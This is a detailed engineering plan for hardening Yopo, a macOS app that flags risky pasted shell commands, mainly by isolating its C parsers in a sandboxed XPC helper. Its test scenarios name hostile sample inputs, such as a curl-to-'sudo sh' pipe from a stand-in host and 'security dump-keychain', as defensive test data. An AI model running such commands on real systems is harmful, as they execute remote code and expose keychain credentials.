---
title: Yopo Rust Hardening - Plan
type: feat
date: 2026-12-17
artifact_contract: ce-unified-plan/v1
product_contract_source: ce-plan-bootstrap
execution: code
---

# Yopo Rust Hardening - Plan

> Revised on 2026-12-17 against `origin/main` at Yopo 0.5.0 (`9bdc73a`). The first draft was written against a stale, untracked 0.3.0 copy of `rust/yopo`. Nothing from that copy carries over: every fact below was re-read from 0.5.0, and the four fixes applied to the stale copy are re-applied here by hand.

## Goal Capsule

- **Objective:** Someone who pastes a hostile command into Yopo for macOS gets either a verdict from an intact parser or an explicit "Not analyzed", and a flaw in a C parser cannot use the app's network access or put its own text into anything the user shares.
- **Means:** Run the tree-sitter and libxml2 parsers in a bundled XPC service that holds only the sandbox entitlement (KTD1), rebuild every report in the app from fixed text (KTD2), and back the detector with evasion tests, fuzz targets and supply-chain checks.
- **Authority:** Product Contract requirements win on behavior. KTDs win on mechanism. The app's own rule holds throughout: it never executes the text it analyzes, and findings are lexical evidence.
- **Execution profile:** One pull request from `feat/yopo-rust-hardening`, branched from `origin/main`.
- **Stop conditions:** If the helper cannot be made to serve the signed bundle (U1), do not build U3 or U4 and do not substitute a spawned child process. U2 has no use without the helper, so skip it; U6 then fuzzes the analysis entry points only, U7 records the tool on the report without a wire field, and U10 documents a single process. Complete the remaining units and report R3 to R6 as unmet in the PR body.
- **Who finishes:** `ce-work` implements and verifies. Notarization with real credentials and long fuzz runs stay with the maintainer.

---

## Product Contract

### Summary

Yopo's Rust app gains a parser helper process with no network access, a report format that a compromised helper cannot use to smuggle text into exports, and a fail-closed path for every helper failure. Around that it gains evasion tests, fuzz targets, a memory ceiling, a truthful sandbox check, a curl-matching User-Agent, HTTPS-only transfers, hardened runtime, optional Developer ID signing and notarization, CI with supply-chain checks and published checksums, and written clipboard rules with a test that guards them.

### Problem Frame

Yopo 0.5.0 parses untrusted text with two C libraries inside the one process that holds outbound network access and the Slack webhook: tree-sitter for shell text, and libxml2 for fetched HTML pages. The clipboard monitor feeds the tree-sitter path automatically on clipboard changes, so hostile text reaches a C parser without the user asking for a check. One parser bug would expose the network and the webhook. Nothing tests the promise that unsupported input never earns "No warning signs found". The sandbox check reads a claimed entitlement, not enforcement. The repository has no CI. Dependency advisories are checked only by the release script. Releases are ad hoc signed without hardened runtime.

### Key Decisions

- **Refuse, don't warn, outside the sandbox** (session-settled: user-approved — chosen over warning and continuing: the C parser must not see untrusted text unconfined). Governs R7.
- **Isolate the parser now** (session-settled: user-directed — chosen over deferring it to a later design round: the user asked for every improvement in this change). Governs R3, R4, R5.
- **Keep the session's hardening** (session-settled: user-approved — chosen over leaving it as notes: it is cheap and was verified on the earlier copy). Governs R15.

### Requirements

**Detector assurance**

- R1. Input that contains a construct outside the supported set never yields code 0 and never reports coverage "Complete within supported syntax". The supported set is the syntax node kinds and command names the scanner in `src/lib.rs` accepts without a `partial` finding; command substitution that wraps only supported commands is inside it.
- R2. Fuzz targets exist for shell analysis and AppleScript analysis, and CI runs each for a short fixed time.

**Parser isolation**

- R3. In a release build, untrusted text is parsed by tree-sitter or libxml2 only in a helper process whose code signature carries the app-sandbox entitlement and no other. This covers every source: the window, a Services selection, the clipboard (command line and monitor), standard input, an inspection download and a discovered page.
- R4. When the helper is missing, crashes, times out or returns a reply the app rejects, the result is "Not analyzed" with code 2, and the monitor stays silent. A release build never falls back to parsing in the app.
- R5. Every string in the terminal report, the JSON and Markdown exports and the Slack message comes from fixed text held by the app. The helper's reply supplies identifiers and bounded numbers. Its previews, indicator values, decoded AppleScript text, installer action rows and discovered commands appear only in the local view, and its inspection target is used only when it occurs verbatim in the sample the app sent.
- R6. The helper terminates itself when its memory footprint passes a fixed ceiling, and R4 then applies.
- R7. A release build refuses to analyze unless the kernel is enforcing the sandbox on the app. Network features additionally require the network entitlement.
- R8. `yopo-rs --stdin` reads the sample from standard input and accepts the same flags as `--clipboard`.

**Inspection**

- R9. Inspection and discovery requests carry the User-Agent the inspected command's tool would send.

**Build and supply chain**

- R10. The build scripts sign with a Developer ID identity when one is named in the environment, and notarize and staple when a notary profile is named. With neither set they sign ad hoc as today.
- R11. Every pull request that touches `rust/yopo` or `fixtures` runs formatting, Clippy, tests, `cargo audit` and `cargo deny` on a macOS runner.
- R12. A release build writes a SHA-256 file beside the ZIP, and a tag-triggered workflow attaches both to a GitHub release.

**Clipboard rules**

- R13. `rust/yopo/SECURITY.md` states the clipboard rules: clipboard text is never written to disk, logs, preferences or notifications, and the monitor is visible and pausable. It describes what 0.5.0 does today.
- R14. A test fails when the app's sources gain a persistence, logging or pasteboard-write call beyond the reviewed ones.

**Carried forward**

- R15. The release-build sandbox gate, hardened runtime signing, the wider invisible-character set and HTTPS-only libcurl ship in this change.

**Audit fixes**

- R16. A result for an earlier sample is never shown beside a later one, a deeply nested page cannot overflow the page parser's stack, an oversized Services selection is refused before it reaches the editor, and while "Select to Check" is off the Services entry shows its hint without activating Yopo or taking focus. (The first and last are session-settled: user-directed.)

### Success Criteria

- A fixed benign sample and a fixed high-risk sample piped to the signed app's `--stdin` mode return codes 0 and 11, with the analysis done by the helper.
- Removing the helper from a copy of the bundle turns the same samples into code 2.
- `codesign -d --entitlements` on the built service shows the app-sandbox entitlement alone.

### Scope Boundaries

- The helper can still read the system pasteboard, because App Sandbox has no entitlement that removes it. This plan removes the helper's network access and its ways to return free text into exports; it does not claim clipboard isolation.
- Isolation does not protect the verdict for a sample that exploits the parser: a compromised helper can return a well-formed report with no findings. The helper also lives for the app session (KTD1), so it can do the same for later samples until Yopo quits.
- Discovered commands are helper text shown as untrusted candidates, bounded by the app-side checks in KTD2. Choosing one analyzes it like any pasted sample.
- The helper has no socket access, but App Sandbox lets any sandboxed process ask LaunchServices to open a URL, and no entitlement removes that. A compromised helper could open an address in the user's browser. This plan does not close that path; `SECURITY.md` states it, and U1 records whether the request succeeds from the signed service.
- libcurl's handling of the HTTPS response during inspection and discovery stays in the app, because that process needs the network. Isolation covers tree-sitter and libxml2 only.
- Considered and not built: a helper status line in `--help`. The bundle smoke checks prove reachability, and every failed check prints the helper wording.
- Whether the helper can read the Slack webhook from the Keychain, silently or after a prompt, is not established here. `SECURITY.md` says so and does not claim the webhook is out of reach.
- A checksum published beside the ZIP detects corruption, not tampering by someone who can replace both. Authenticity waits for the notarized release.
- Homebrew packaging, Intel or universal builds, and a new identifier for the app bundle are out. The helper gets its own identifier.
- The hand-written AppleScript parser and the standalone-URL check are safe Rust. The URL check stays in the app; AppleScript analysis moves to the helper only because it calls the shell path.
- Considered and not built: one helper process per request. A spike showed launchd delays the relaunch of a helper that exited within ten seconds, which would make every second check in the window wait ten seconds.
- Considered and not built: a runtime check in the helper that it lacks the network entitlement. The build-time `codesign` check already proves R3, and a tampered helper would drop the check.
- Considered and not built: an in-app fallback parser for a missing helper, and a spawned child process for the bare command-line binary. Both defeat R3; a sandboxed child inherits its parent's network access.
- Considered and not built: counting allocators for tree-sitter and Rust. They would not see libxml2's allocations; the footprint watchdog in KTD4 covers all three.

#### Deferred to Follow-Up Work

- A notarized release, which needs the maintainer's Developer ID certificate and notary profile. Which artifact a tag publishes once both exist is the maintainer's call at that point.
- Long fuzzing runs and triage of what they find.
- Detector gaps the evasion tests expose that need more than a small fix. Each is listed in the PR body.
- Fuzzing the C shim in `src/xpc.c`. It handles one length-capped blob each way.

---

## Planning Contract

### Key Technical Decisions

- KTD1. **Bundled XPC service over the C `xpc` API, alive for the app session.** The helper lives at `Yopo.app/Contents/XPCServices/local.yopo.rust.parser.xpc`, is started by launchd on first use, and speaks `xpc_main` and `xpc_connection_*` through a C shim. A spawned child is rejected because it inherits the app's sandbox, network included; a service gets its own. The C API is chosen over `NSXPCConnection` to keep AppKit out of the helper: the helper binary links with `-dead_strip_dylibs` and references none of the app's Objective-C, so its load commands list neither AppKit nor libcurl. The shim passes one operation number and one length-capped data blob each way. Each request runs under a four-second watchdog in the helper that exits the process. The helper refuses to serve unless the sandbox is enforced on it. Serves R3. (session-settled: user-directed — chosen over deferring isolation: the user asked for every improvement in this change)
- KTD2. **Structured wire report, rebound in the app.** The helper returns JSON that holds finding identifiers, levels, lines, positions and messages; layer kinds and previews; indicators; the decoded AppleScript text; installer action rows; and the inspection target with its tool. One library function turns it back into a `Report`, given the sample bytes the app sent. That function:
  - accepts a finding only when its identifier and message pair is in a static table, with the one generated message (the nvm version warning) checked by regenerating it from its numbers. As built, the table is written by hand beside the rebuild function, and a test reads the scanner's source, collects every message literal passed to `add`, and fails if the table and the scanner differ in either direction. This replaced the planned "every call site passes a table entry" because it gives the same guarantee without touching every call site;
  - accepts layer kinds, indicator kinds and action headings only from static lists;
  - carries each action's comparison key as an opaque string of at most 32 KiB, exempt from the printable-ASCII rule, used only for the local comparison with the reference catalog and never placed in a view or export;
  - checks levels against 0, 10 and 11, and the tool against `curl` and `wget`;
  - requires finding orders to be a permutation, bounds every line by the sample's line count or, inside a derived layer, by the input limit, every layer index by the number of layers in the reply, every span by the sample length, and layers, indicators and actions by the hard caps the scanner applies (32, 64, 64). Findings have only a soft limit in `Report::add`, so their bound is 64 plus three per table entry;
  - requires previews, indicator values and action text to be in the form the scanner emits: printable ASCII, apart from the fixed truncation marker and the fixed suffix of URL indicators;
  - keeps the target only when it passes `remote::host` and occurs verbatim in the sample, and otherwise rebuilds the report with no target.

  Anything else unknown or out of range rejects the whole reply. The page-snippet operation has its own reply, a list of candidate commands, which the app filters itself: the extractor's existing limits (at most 12, each at most 4096 bytes of single-line printable ASCII with an allowed first word, no duplicates) are re-applied in the app, and a candidate is dropped unless every `https://` address in it occurs verbatim in the page bytes the app fetched. A reply that breaks the count or size limits is a failed discovery. A helper that exits on a limit is relaunched by launchd after up to ten seconds; checks in that window return "Not analyzed". All existing `Report` methods then run in the app unchanged. Serves R4, R5.
- KTD3. **One routing hook in the library.** `analyze` and the page-snippet extraction consult a process-wide route set once at startup. The app's release build sets it to the XPC client first thing in `main`; the helper, tests and debug builds leave it unset and parse in process. Every caller of `check`, `check_applescript`, `check_installer` and the monitor classifier is covered without being edited, which is what lets `tests/window.m` and `tests/monitor-native.m` keep their symbols. Discovery asks the helper only for the page's candidate commands, then checks each candidate through the same routed `check`, so candidate risk and target come from validated reports.
- KTD4. **Memory ceiling by a footprint watchdog.** A thread in the helper reads the process's physical footprint every 20 ms and exits the process past 256 MiB. It is one mechanism for tree-sitter, libxml2 and Rust. Serves R6.
- KTD5. **Five-second reply timeout.** The helper stops parsing at two seconds and its watchdog fires at four. The app waits up to five, then cancels the connection and applies R4.
- KTD6. **Two sandbox predicates.** "Enforced" is true when the process claims the app-sandbox entitlement and `sandbox_check` reports the kernel is enforcing it. "Network allowed" adds the network entitlement. The analysis gate and the helper use the first; inspection, discovery and Slack use the second. Serves R7.
- KTD7. **Refuse outside the sandbox.** Release builds exit with code 2 before reading input when the sandbox is not enforced. `--help` still exits 0. The bare `target/release/yopo-rs` therefore no longer analyzes; the README examples move to the bundled path. Serves R7, R15. (session-settled: user-approved — chosen over warning and continuing: the C parser must not see untrusted text unconfined)
- KTD8. **Debug builds parse in process.** `cargo test` never launches the service. The signed bundle is covered by the smoke checks in the Verification Contract.
- KTD9. **Fuzz crate outside the main lockfile.** `rust/yopo/fuzz` is its own Cargo workspace with `cargo-fuzz` targets, so the app's `Cargo.lock` and `THIRD_PARTY_NOTICES` gain nothing. It needs nightly Rust, which only CI has.
- KTD10. **No new runtime crates.** Evasion property tests use a small deterministic generator written in the test file.
- KTD11. **User-Agent from the running libcurl.** For a `curl` command, a standalone URL or a discovered page the header is `curl/` plus the version `curl_version_info` reports, which matches `/usr/bin/curl` on the same Mac. For a `wget` command it is a fixed `Wget/1.25.0`. Serves R9.
- KTD12. **Actions pinned by commit.** New workflows reference third-party actions by full commit SHA and request read-only permissions, except the release job's `contents: write`.
- KTD13. **Hardened runtime on every signature.** The service is signed first, then the app, both with `--options runtime`. Serves R15. (session-settled: user-approved — chosen over leaving it as a note: cheap and verified on the earlier copy)

### High-Level Technical Design

```mermaid
sequenceDiagram
  participant U as Window, Services, clipboard, monitor or stdin
  participant A as yopo-rs (app: UI, network, Keychain)
  participant H as yopo-parser (XPC service: sandbox only)
  U->>A: sample text
  A->>A: sandbox enforced? else code 2
  A->>H: operation + bytes, 5 s limit
  H->>H: parse under 2 s deadline, 4 s watchdog, 256 MiB ceiling
  alt reply arrives
    H-->>A: wire report (ids, numbers, previews)
    A->>A: rebind to fixed text, validate, re-check target
    A-->>U: verdict, local view, redacted exports
  else crash, timeout, missing service or rejected reply
    A-->>U: Not analyzed, code 2
  end
```

Inspection downloads and discovered pages follow the same path: the app fetches the bytes, then sends them to the helper.

### Output Structure

```text
rust/yopo/
  SECURITY.md
  deny.toml
  parser.entitlements
  parser-Info.plist
  src/bin/parser.rs
  src/route.rs
  src/wire.rs
  src/xpc.c
  tests/evasion.rs
  tests/hygiene.rs
  tests/route.rs
  tests/wire.rs
  tests/memory-ceiling.c
  tests/test-memory-ceiling.sh
  fuzz/.gitignore
  fuzz/Cargo.toml
  fuzz/fuzz_targets/shell.rs
  fuzz/fuzz_targets/applescript.rs
fixtures/evasion/cases.txt
.github/workflows/rust.yml
.github/workflows/rust-release.yml
```

### Assumptions

- `--stdin` is an acceptable new command-line mode. It exists so the signed bundle can be tested without touching the real clipboard.
- 256 MiB and five seconds are reasonable limits for a 256 KiB sample and a 2 MiB page.
- `Wget/1.25.0` is an acceptable fixed User-Agent for wget commands; the real value depends on a wget the Mac may not have.
- Release tags keep the repository's existing `v<version>` form (`v0.2.0` to `v0.5.0`).
- libcurl sends no User-Agent unless one is set. U7 confirms this against the curl documentation before relying on it.
- The repository has no workflows on `origin/main`, so the two new ones are the only CI.
- Other branches in flight will need to rebase over the changes to `main.rs`, `inspection.rs` and the build scripts. The routing hook (KTD3) keeps that surface small.

### Risks & Dependencies

| Risk | Mitigation |
|---|---|
| The XPC service does not launch from the real bundle | A spike with the same signing proved the round trip from a bundled command-line client; U1 repeats it on the real app first |
| A hung or crashed helper freezes the window or the monitor | KTD5 timeout; R4 result; monitor calls already run off the main thread |
| The message table drifts from the messages the scanner emits | Call sites pass table entries (KTD2), so there is one source; every fixture is also round-tripped |
| The window's check runs on the main thread, so a silent helper freezes it for up to five seconds | Accepted: the same thread already blocks during in-process parsing, bounded at two seconds today |
| The monitor adds a process hop to each clipboard change | The app picks the language locally and calls the helper only for text that looks like a command or script |
| `cargo-audit`, `cargo-deny`, `cargo-fuzz` and nightly Rust are not installed locally | Install the first two with `cargo install`; fuzzing and nightly run in CI only and are reported as unverified locally |
| `sandbox_check` is not in a public header | Declared by hand; the spike showed it returns 1 in both processes; the entitlement check remains as the second condition |
| No Developer ID credentials in this environment | The ad hoc path is the tested one; the identity path is syntax-checked and reported as unverified |
| The native window and monitor tests break | KTD3 leaves their symbols alone; both test builds are compiled as part of verification |

### Sources & Research

- `origin/main` at `9bdc73a`: `rust/yopo/src/main.rs`, `lib.rs`, `report.rs`, `remote.rs`, `inspection.rs`, `discovery.rs`, `monitor.rs`, `actions.rs`, `static_html.c`, `macos.m`, `build.rs`, both build scripts and the native test build scripts.
- Baseline on that commit: `cargo test --locked` passes 63 tests with 3 ignored.
- Spike (scratch, not in the repository): a sandboxed, ad hoc signed, hardened command-line client inside an app bundle reached its bundled XPC service; `sandbox_check(getpid(), NULL, 0)` returned 1 in both; a helper that exited after each reply was relaunched only after ten seconds within one client process.
- tree-sitter 0.25.10 and libxml2 are the two C parsers; `static_html.c` parses with `HTML_PARSE_NONET`.

---

## Implementation Units

| Unit | Title | Key files | Depends on |
|---|---|---|---|
| U1 | Sandbox predicates, hardening and service skeleton | `src/macos.m`, `src/xpc.c`, `src/bin/parser.rs`, `build.rs`, `build-local.sh` | - |
| U2 | Wire report | `src/wire.rs`, `tests/wire.rs` | - |
| U3 | Analysis through the helper | `src/route.rs`, `src/main.rs`, `src/discovery.rs`, `src/xpc.c` | U1, U2 |
| U4 | Memory ceiling | `src/xpc.c`, `tests/test-memory-ceiling.sh` | U3 |
| U5 | Evasion tests | `tests/evasion.rs`, `fixtures/evasion/cases.txt` | - |
| U6 | Fuzz targets | `fuzz/` | U2 |
| U7 | User-Agent | `src/remote.rs`, `src/wire.rs`, `src/macos.m`, `src/inspection.rs` | U2, U3 |
| U8 | Developer ID and notarization | `build-local.sh`, `build-release.sh` | U1 |
| U9 | CI and checksums | `.github/workflows/`, `deny.toml` | U6, U8 |
| U10 | Clipboard rules and docs | `SECURITY.md`, `tests/hygiene.rs`, `README.md` | U3 |
| U11 | Audit fixes in the window and page parser | `src/main.rs`, `src/workspace.h`, `src/monitor.h`, `src/static_html.c` | U3 |

### U1. Sandbox predicates, hardening and service skeleton

- **Goal:** Prove the bundled service answers the signed app, give both processes a truthful sandbox check, and re-apply the carried-forward hardening.
- **Requirements:** R3, R7, R15.
- **Dependencies:** none.
- **Files:** `rust/yopo/src/macos.m`, `rust/yopo/src/slack.h`, `rust/yopo/src/xpc.c` (new), `rust/yopo/src/bin/parser.rs` (new), `rust/yopo/build.rs`, `rust/yopo/Cargo.toml`, `rust/yopo/parser.entitlements` (new), `rust/yopo/parser-Info.plist` (new), `rust/yopo/build-local.sh`, `rust/yopo/src/main.rs`, `rust/yopo/src/inspection.rs`, `rust/yopo/src/lib.rs`, `rust/yopo/tests/applescript.rs`, `rust/yopo/tests/window.m`.
- **Approach:**
  1. Split the sandbox check per KTD6 and move each caller to the predicate it needs. Add the release-build gate per KTD7.
  2. Add the helper binary and the C shim with one echo operation, the per-request watchdog and the helper's own sandbox check.
  3. Add the client call: connect by service name, send, wait per KTD5, cancel on failure.
  4. Package and sign the service inside the app per KTD13, with the link setup KTD1 requires.
  5. Prove the round trip with a temporary echo call from the signed bundle. U3 replaces the echo; nothing of it ships.
  6. Restrict both libcurl handles to HTTPS, and add U+061C, U+2028 and U+2029 to the invisible set.
  7. Add the `--stdin` mode per R8, capped at the existing input limit. It lives here so it ships even on the stop path.
- **Execution note:** Packaging first. Prove the round trip from the signed bundle before writing U2 or U3. The invisible-character change is test-first.
- **Test scenarios:**
  - Signed bundle, `--help`: prints sandbox active and exits 0. Bare release binary, `--help`: exits 0.
  - Bare release binary, any analysis mode: exits 2 with the sandbox message and reads no input.
  - Shell and AppleScript samples containing U+2028, U+2029 or U+061C raise the `invisible` finding, and the decoded view does not contain the raw character.
- **Verification:** `codesign -d --entitlements` on the service shows only the app-sandbox key, both signatures show the runtime flag, and `otool -L` on the helper lists neither AppKit nor libcurl. The native window test still compiles.

### U2. Wire report

- **Goal:** Let a `Report` cross a process boundary without carrying free text into exports.
- **Requirements:** R4, R5.
- **Dependencies:** none.
- **Files:** `rust/yopo/src/wire.rs` (new), `rust/yopo/src/lib.rs`, `rust/yopo/src/report.rs`, `rust/yopo/src/actions.rs`, `rust/yopo/src/remote.rs`, `rust/yopo/tests/wire.rs` (new).
- **Approach:** Implement KTD2 as two library functions, one that serializes a `Report` and one that validates and rebuilds it. The static tables live beside the rebuild function. A source-scanning test, not a debug assertion, keeps the table equal to the scanner's messages.
- **Patterns to follow:** `Report::export` and `Report::local_view` in `src/report.rs` for JSON shape; `escaped` for the preview form.
- **Test scenarios:**
  - Every row of `fixtures/command-check/cases.tsv`, each AppleScript fixture and each installer fixture under `tests/fixtures`: serialize, rebuild, and compare `render`, `export`, `markdown`, `local_view`, `code`, `target`, `actions` rows and keys, `actions_partial` and `sensitive_transfer` with the original.
  - A reply with an unknown finding identifier, or a known identifier paired with a different message: rejected.
  - A reply with level 5, a repeated finding order, or more findings, layers, indicators or actions than KTD2's bounds: rejected.
  - A sample with 64 `rm` lines followed by `security dump-keychain` round-trips with code 11.
  - An action key containing non-ASCII text round-trips unchanged.
  - A reply whose target is `https://127.0.0.1/x`, `http://get.invalid/x`, or a valid public HTTPS URL that does not occur in the sample: rebuilt with no target.
  - A reply with a line number beyond the sample, a layer index beyond the reply's layers, or a span past the sample's end: rejected.
  - A preview, indicator value or action text containing an escape character or U+202E: rejected.
  - A preview longer than 4096 bytes round-trips with its truncation marker intact.
  - Truncated JSON, an empty reply and a reply of the wrong JSON type: rejected without a panic.
- **Verification:** Removing one entry from the message table makes the round-trip test fail.

### U3. Analysis through the helper

- **Goal:** Route every release-build parse through the service and fail closed.
- **Requirements:** R3, R4, R8.
- **Dependencies:** U1, U2.
- **Files:** `rust/yopo/src/route.rs` (new), `rust/yopo/src/lib.rs`, `rust/yopo/src/main.rs`, `rust/yopo/src/discovery.rs`, `rust/yopo/src/xpc.c`, `rust/yopo/src/bin/parser.rs`, `rust/yopo/build.rs`, `rust/yopo/tests/route.rs` (new), `rust/yopo/tests/build-monitor.sh`.
- **Approach:**
  0. All route scenarios live in `tests/route.rs`, its own test binary. It installs one route function once; the function reads a test-controlled static to return a serialized report, nothing or garbage, the scenarios run under one mutex, and the serialized report comes from the helper's serve entry point, which does not consult the route. The page-snippet extractor moves from the app's `discovery.rs` into the library so the helper can call it, and `tests/build-monitor.sh` gains `-lxml2` for that.
  1. Add the routing hook per KTD3 and a library entry point the helper calls to serve one operation: shell, AppleScript, installer or page snippets.
  2. Replace the skeleton's echo with that entry point.
  3. Move the page-snippet extraction behind the hook, so libxml2 runs in the helper in release.
  4. Map every failure to an invalid report with its own "helper did not respond" wording per R4.
- **Test scenarios:**
  - With a test route that returns a serialized report, `check` returns the rebuilt report; with one that returns nothing or garbage, it returns code 2 and the helper wording.
  - With a test route installed, the monitor classifier stays silent when the route fails.
  - A snippet reply with 13 candidates or a 5000-byte candidate is a failed discovery. A candidate containing U+202E or a newline, or whose address is absent from the page, is dropped. A candidate whose address is in the page keeps its target.
  - Debug build with no route: the existing 63 tests still pass.
  - `--stdin` with `echo hello`: code 0. With `security dump-keychain`: code 11.
  - `--stdin` with input over 256 KiB or containing a NUL byte: code 2.
  - `--stdin --json` output contains none of the sample's text.
  - Signed bundle with the service directory removed from a copy: code 2 and the helper wording.
  - Signed bundle, two analyses in a row: both succeed.
- **Verification:** With the helper present the signed bundle returns the same codes as a debug build for the fixed samples, and `tests/build-monitor.sh` still builds.

### U4. Memory ceiling

- **Goal:** Bound what a pathological input can make the helper allocate.
- **Requirements:** R6.
- **Dependencies:** U3.
- **Files:** `rust/yopo/src/xpc.c`, `rust/yopo/tests/memory-ceiling.c` (new), `rust/yopo/tests/test-memory-ceiling.sh` (new).
- **Approach:** Implement KTD4 as one C function the helper starts before `xpc_main`.
- **Test scenarios:**
  - A native test program starts the watchdog with a small limit, allocates and touches memory past it, and is observed to exit with the watchdog's status.
  - The same program under the limit runs to completion.
- **Verification:** The fixed samples still pass through the signed bundle with the real ceiling. The kill is not exercised inside the real helper; it reaches the app through the same connection-error path as the missing-service check in U3.

### U5. Evasion tests

- **Goal:** Turn "unsupported input never looks clean" into a tested invariant.
- **Requirements:** R1.
- **Dependencies:** none.
- **Files:** `rust/yopo/tests/evasion.rs` (new), `fixtures/evasion/cases.txt` (new), `rust/yopo/src/lib.rs` when a small fix is needed.
- **Approach:** A corpus file lists one evasion per line. A property test splices unsupported constructs into benign supported commands at generated positions per KTD10. Fix the detector when a failure needs a small change; otherwise move the case to a separate known-gaps list that asserts today's behavior, outside the invariant check, and name it in the PR. The monitor stays silent on inconclusive verdicts by existing policy, so the invariant is asserted on `check` and `check_applescript` only. `coverage()` treats an `invisible` finding like `partial`, as `Report::target` already does, so text with hidden characters no longer reports complete coverage; `src/report.rs` is in this unit's files.
- **Test scenarios:**
  - Each corpus line scores at least 10 and coverage is not "Complete within supported syntax". The corpus covers variable expansion, command substitution that contains an unsupported or dynamic command, backticks, redirection, heredocs, process substitution, `eval`, `source`, function definitions, aliases, environment prefixes, subshells, globs, brace expansion, unknown commands, absolute paths outside system directories, line continuations inside command names, and invisible or bidirectional characters.
  - Two thousand generated combinations of a benign base and one to three spliced constructs: none scores 0.
  - The benign bases alone score 0, so the test cannot pass by flagging everything.
  - The same constructs embedded in a `do shell script` literal in AppleScript mode each produce a `partial` finding and coverage other than "Complete within supported syntax", while a benign base embedded the same way produces neither.
  - Severity is preserved: every row of `fixtures/command-check/cases.tsv` that scores 11 still scores 11 after each supported wrapper (`sudo`, `env`, `command`, `exec`, `nohup`) is placed before the command and before a piped shell stage, and after one to three unsupported constructs are appended as separate statements. By code reading `curl http://get.invalid/x | sudo sh` scores 10 today where the same command without `sudo` scores 11; this scenario is expected to fail first and drive that fix.
- **Verification:** The test fails when a supported-command match arm is changed to accept an unknown command.

### U6. Fuzz targets

- **Goal:** Make crash and hang hunting a one-command job.
- **Requirements:** R2.
- **Dependencies:** U2.
- **Files:** `rust/yopo/fuzz/Cargo.toml` (new), `rust/yopo/fuzz/fuzz_targets/shell.rs` (new), `rust/yopo/fuzz/fuzz_targets/applescript.rs` (new), `rust/yopo/fuzz/.gitignore` (new).
- **Approach:** Per KTD9. Each target feeds UTF-8 input to one analysis entry point and to the wire round trip, and asserts the report methods do not panic. Seed corpora come from the existing fixtures.
- **Test expectation:** none locally -- the targets need nightly Rust and `cargo-fuzz`. CI runs them in U9.
- **Verification:** The fuzz crate's manifest resolves and `cargo metadata` succeeds for it on stable.

### U7. User-Agent

- **Goal:** Stop servers from telling Yopo's request apart from the real tool by a missing header.
- **Requirements:** R9.
- **Dependencies:** U2, U3.
- **Files:** `rust/yopo/src/remote.rs`, `rust/yopo/src/wire.rs`, `rust/yopo/tests/wire.rs`, `rust/yopo/tests/url.rs`, `rust/yopo/src/inspection.rs`, `rust/yopo/src/macos.m`, `rust/yopo/README.md`.
- **Approach:** Record which tool the inspection target came from, carry it across the wire report, and set the header per KTD11. Confirm libcurl's default in the curl documentation first and note the result in the README's inspection section.
- **Test scenarios:**
  - A `curl` command target and a standalone URL report tool `curl`; a `wget` command target reports `wget`.
  - The header builder returns `curl/` followed by a dotted version for curl and the fixed value for wget.
  - A wire report whose tool is neither value is rejected.
- **Verification:** `curl_easy_setopt` accepts the header and the existing inspection tests pass. The header on the wire is not observed, because inspection refuses loopback and plain HTTP.

### U8. Developer ID and notarization

- **Goal:** Let the maintainer ship a verifiable build without changing the default.
- **Requirements:** R10.
- **Dependencies:** U1.
- **Files:** `rust/yopo/build-local.sh`, `rust/yopo/build-release.sh`, `rust/yopo/README.md`.
- **Approach:** `YOPO_SIGN_IDENTITY` selects the identity and adds a secure timestamp. `YOPO_NOTARY_PROFILE` makes the release script submit the ZIP with `notarytool`, staple the app and rebuild the ZIP. The ad hoc assertion in the release script applies only when no identity is set.
- **Test expectation:** none -- shell packaging. The ad hoc path is exercised by every build; the identity path cannot run without credentials.
- **Verification:** With neither variable set the build produces the signed bundle, and `sh -n` accepts both scripts.

### U9. CI and checksums

- **Goal:** Check dependencies and the build on every change, and publish a checksum with each release.
- **Requirements:** R2, R11, R12.
- **Dependencies:** U6, U8.
- **Files:** `.github/workflows/rust.yml` (new), `.github/workflows/rust-release.yml` (new), `rust/yopo/deny.toml` (new), `rust/yopo/build-release.sh`.
- **Approach:**
  1. `rust.yml` runs on pull requests and pushes that touch `rust/yopo` or `fixtures`, on a macOS runner: formatting, Clippy, tests, `cargo audit`, `cargo deny check`, the signed build with its smoke checks, and a sixty-second run of each fuzz target on nightly.
  2. `deny.toml` covers advisories, sources limited to crates.io, duplicate versions and a license allowlist that fits the current tree.
  3. The release script writes `<zip>.sha256`.
  4. `rust-release.yml` runs on `v*` tags, runs the release script and attaches the ZIP and checksum to a GitHub release.
  5. Pin actions and permissions per KTD12.
- **Test expectation:** none -- configuration. Its proof is the first CI run on the pull request.
- **Verification:** `cargo deny check` and `cargo audit` pass locally when the tools install; the workflow files parse as YAML.

### U10. Clipboard rules and docs

- **Goal:** Write down what the clipboard monitor may do and guard it.
- **Requirements:** R13, R14.
- **Dependencies:** U3.
- **Files:** `rust/yopo/SECURITY.md` (new), `rust/yopo/tests/hygiene.rs` (new), `rust/yopo/README.md`.
- **Approach:** `SECURITY.md` holds the threat model in brief, the process split, what each process may hold, the limits named in Scope Boundaries, and the clipboard rules as 0.5.0 implements them. The hygiene test reads the files under `src/` and compares the count of each file-write, preferences, logging and pasteboard-write call per file with a reviewed table, so a new call fails until the table and `SECURITY.md` are updated together. Update the README for the bundled command-line path, `--stdin`, the helper and the new environment variables.
- **Test scenarios:**
  - Current sources match the reviewed table.
  - A source string containing `NSLog(`, `os_log(`, `std::fs::write` or `writeToFile` fails the scanner function when fed to it directly.
  - A second `NSUserDefaults` write or a second `writeToURL` in a file that has one fails it.
- **Verification:** The README's commands match the paths the build produces.

### U11. Audit fixes in the window and page parser

- **Goal:** Close the weaknesses the 0.5.0 audit found outside the parser boundary.
- **Requirements:** R16.
- **Dependencies:** U3.
- **Files:** `rust/yopo/src/main.rs`, `rust/yopo/src/workspace.h`, `rust/yopo/src/monitor.h`, `rust/yopo/src/static_html.c`, `rust/yopo/src/discovery.rs`, `rust/yopo/tests/window.m`.
- **Approach:**
  1. Stale-result race (user-requested): take the inspection revision before the confirmation dialog opens, for both inspection and discovery, so a result for an older sample is dropped. Refuse the monitor's "Review" action while a modal dialog is up or an inspection is running, as `checkSelection` already does.
  2. Give `walk` and `plain` in `static_html.c` a depth counter that stops at 256 levels.
  3. Reject a Services selection longer than 262,144 UTF-16 units before it reaches the editor.
  4. Services activation (user-requested): when "Select to Check" is off, the service keeps a visible hint but shows it without activating Yopo or taking key focus, so another process cannot use it to steal focus. Reuse the monitor's non-activating panel if it fits; otherwise present the existing message in a panel that does not become key. The hint carries fixed text only, never the selection.
- **Test scenarios:**
  - A page nested 100,000 levels deep returns no candidates and does not crash.
  - A page with a command nested 50 levels deep still yields the candidate.
  - The native window test gains a case where the sample changes between the request and the result, and asserts the stale result is not presented. It is compiled here and run by the maintainer.
